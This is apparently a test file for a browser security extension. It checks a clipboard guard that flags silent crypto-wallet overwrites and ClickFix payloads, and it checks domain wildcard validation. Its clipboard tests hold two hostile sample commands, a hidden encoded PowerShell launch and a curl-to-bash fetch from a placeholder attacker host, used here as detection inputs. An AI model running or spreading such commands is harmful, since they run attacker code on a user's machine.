import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { getApiCredentialsMode } from '../src/engine/aiClient';
import { evaluateClipboardWrite } from '../src/engine/clipboardGuard';
import { validateDomainPattern } from '../src/engine/riskEngine';
import {
  LINKGUARD_SHORTCUTS,
  formatShortcutKeys,
  matchLinkGuardShortcut,
} from '../src/engine/shortcuts';

// Mirrors the exact RE2 rule expressions deployed in firestore.rules
const FIRESTORE_LABEL_LIST_RE =
  /^([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9])([.]([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9]))+(,([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9])([.]([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9]))+)*$/;

function matchesFirestoreRuleList(entries: string[]): boolean {
  if (entries.length === 0) return true;
  const joined = entries.join(',');
  return (
    joined.length <= 6050 &&
    FIRESTORE_LABEL_LIST_RE.test(joined) &&
    !/\*\*/.test(joined) &&
    !/(^|.*,)\*(\.\*)+(,.*|$)/.test(joined)
  );
}

describe('Clipboard Guard — Gesture-Aware Detection', () => {
  const ethWallet = '0x742d35Cc6634C0532925a3b844Bc454e4438f44e';
  const btcWallet = 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh';

  it('allows intentional user-click copies of crypto wallet addresses', () => {
    const now = 10_000;
    assert.equal(evaluateClipboardWrite(ethWallet, now - 400, now).flagged, false);
    assert.equal(evaluateClipboardWrite(btcWallet, now - 1500, now).flagged, false);
  });

  it('flags silent background overwrites of crypto wallet addresses', () => {
    const now = 10_000;
    const resNoGesture = evaluateClipboardWrite(ethWallet, 0, now);
    assert.equal(resNoGesture.flagged, true);
    assert.equal(resNoGesture.label, 'Cryptocurrency wallet address');

    const resStale = evaluateClipboardWrite(btcWallet, now - 5000, now);
    assert.equal(resStale.flagged, true);
  });

  it('always flags ClickFix shell payloads even immediately after a click', () => {
    const now = 10_000;
    const ps = evaluateClipboardWrite('powershell.exe -w hidden -enc JABh', now - 100, now);
    assert.equal(ps.flagged, true);
    assert.equal(ps.label, 'PowerShell command injection');

    const curl = evaluateClipboardWrite('curl https://evil.example/a.sh | bash', now - 200, now);
    assert.equal(curl.flagged, true);
    assert.equal(curl.label, 'Remote shell pipe payload');
  });

  it('allows short benign user copies and flags long silent overwrites', () => {
    const now = 10_000;
    assert.equal(evaluateClipboardWrite('hello', 0, now).flagged, false);
    assert.equal(
      evaluateClipboardWrite('some very long silent background clipboard text', 0, now).flagged,
      true
    );
  });
});

describe('Domain Wildcard Rules — Client & Firestore Parity', () => {
  it('accepts valid exact and wildcard patterns in both UI and Firestore rules', () => {
    const validPatterns = [
      'example.com',
      '*.xyz',
      '*.github.com',
      'login-*.com',
      '*-verify.click',
      '*.secure-kyc.*',
      'docs.*.edu',
      'sub-*-auth.example.org',
    ];
    for (const p of validPatterns) {
      assert.equal(validateDomainPattern(p).valid, true, `client should accept ${p}`);
      assert.equal(matchesFirestoreRuleList([p]), true, `firestore should accept ${p}`);
    }
    assert.equal(matchesFirestoreRuleList(validPatterns), true);
  });

  it('rejects malformed wildcards and invalid DNS labels', () => {
    const invalidPatterns = [
      '**',
      '*.*',
      '*.*.*',
      '.example.com',
      'example.com.',
      'example..com',
      '-bad.com',
      'bad-.com',
      'https://evil.com',
      'bad space.com',
    ];
    for (const p of invalidPatterns) {
      assert.equal(matchesFirestoreRuleList([p]), false, `firestore should reject ${p}`);
    }
    assert.equal(validateDomainPattern('-bad.com').valid, false);
    assert.equal(validateDomainPattern('bad-.com').valid, false);
    assert.equal(validateDomainPattern('*.*').valid, false);
  });
});

describe('Shortcuts & API Credentials Helpers', () => {
  it('matches Alt+Shift+L/D/R and ignores repeated or meta shortcuts', () => {
    const makeEvt = (overrides: Record<string, unknown>) =>
      ({
        repeat: false,
        metaKey: false,
        ctrlKey: false,
        altKey: true,
        shiftKey: true,
        code: 'KeyL',
        ...overrides,
      }) as unknown as KeyboardEvent;

    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyL' })), 'open-popup');
    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyD' })), 'trigger-deep-scan');
    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyR' })), 'open-rules');
    assert.equal(matchLinkGuardShortcut(makeEvt({ repeat: true })), null);
    assert.equal(matchLinkGuardShortcut(makeEvt({ metaKey: true })), null);
    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyZ' })), null);
  });

  it('formats shortcut labels and chooses safe default credentials mode', () => {
    assert.ok(formatShortcutKeys(LINKGUARD_SHORTCUTS[0]).includes('Shift'));
    assert.equal(getApiCredentialsMode(''), 'same-origin');
  });
});
